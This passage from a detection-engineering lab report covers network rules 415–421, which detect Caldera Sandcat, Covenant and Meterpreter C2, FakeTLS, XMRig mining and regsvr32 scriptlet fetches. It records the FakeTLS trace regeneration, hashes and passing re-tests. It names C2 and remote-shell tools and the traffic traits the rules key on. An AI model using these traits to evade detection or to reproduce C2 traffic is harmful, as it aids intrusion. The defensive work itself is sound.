  - Lab subject==issuer certificate (Rex generates distinct names; rule 418 keys on the missing SAN, which both have).
  - Lab Sandcat UA `Go-http-client/1.1` (the source default is the Chrome/60 string; rule 415 accepts both).
- **Status PARTIAL** for the reasons at the top. Every written rule individually PASSes its gate.

## Revision 2026-12-06 — g3-faketls attack trace regenerated (rule 419 re-test)

The lab builders regenerated `traces/g3-faketls/attack.pcap` to fix a lab bug. The ServerHello random, session id and key_share, and the fixed-length records 0x17/0x343/0x119/0x45, are now math/rand bytes as in FakeTLS server.go @a8895ce lines 59–92, instead of zeros.
- Old trace sha256 `aa1458ef9222dad5ab8f236afcc5375597702ab58f1c6e3005de2f0f654f458d`; new trace sha256 `082c3853bb55fe6ef2f265336166ca9bdb4fd512884101dc8178adf1f724b0e2`.
- In the new trace, frame 6 is the ServerHello and frame 10 (1228 bytes) carries the four server records coalesced. All four are 23 bytes or longer, so rule 419 rightly ignores them.
- **Re-test:** I re-ran `mmt-test-rule` on the new trace with the same benign set as before (the other 13 G3 traces and the 8 benign-noise traces). Result: **RESULT PASS**, with 2 attack alerts (frames 14 and 18: the 3- and 9-byte command records) and 0 alerts on all 21 negatives. Log: `lab/mmt/G3/logs/logs-419.txt`.
- **Rule 419 unchanged:** it never depended on the zero bytes (see "Deviations"). The per-technique table counts still hold.
- **v3 (regenerated again):** the ClientHello is now byte-faithful to FakeTLS client.c @a8895ce: a fixed 103-byte template, an SNI from client.c's list, and glibc rand()/srand(time(0)) reproduced so that key_share = interleave(client_random, session_id).
  - Trace sha256 `b88e47d059ed7b6b59c9a18b71fb7c5db849b5d24ef9b310ce9991f004c550ce` (v2 `082c3853…`, v1 `aa1458ef…`).
  - Frame 6 is the ServerHello; the server records are frames 10, 12, 14 and 16 (each a whole record of 23 bytes or more, not flagged).
  - **Re-test on v3:** same benign set (the other 13 G3 traces and the 8 benign-noise traces). Result: **RESULT PASS**, with 2 attack alerts (frames 20 and 24: the 3- and 9-byte command records) and 0 alerts on all 21 negatives. Log: `lab/mmt/G3/logs/logs-419.txt` (now the v3 run).
  - **Rule 419 unchanged** on v3 as well.

## Files

- Rules: `examples/2026-12-06-attack-us26-batch3/mmt-rules/{415.caldera_sandcat_http_c2,416.covenant_default_http_profile,417.meterpreter_http_uri_checksum,418.tls_no_sni_cert_without_san,419.faketls_short_appdata_record,420.xmrig_stratum_login_submit,421.regsvr32_sct_scriptlet_fetch}.xml`
- Lab: `examples/2026-12-06-attack-us26-batch3/lab/mmt/G3/`: `msf_long_uri.pcap`, `msf_uri_edge.pcap`, `xmrig_compact.pcap` (crafted); `tls_nosni_san.pcap`, `tls_nosni_nosan.pcap` (real TLS); generators `gen_msf_long_uri.py`, `gen_g3_extra.py`, `gen_tls_nosni.sh`; `SHA256SUMS`; `logs/` (test_rule outputs: `logs-<id>.txt` main gate, `logs-<id>-<trace>.txt` extra traces, `xlogs-<id>.txt` pcapng + cross-group negatives).
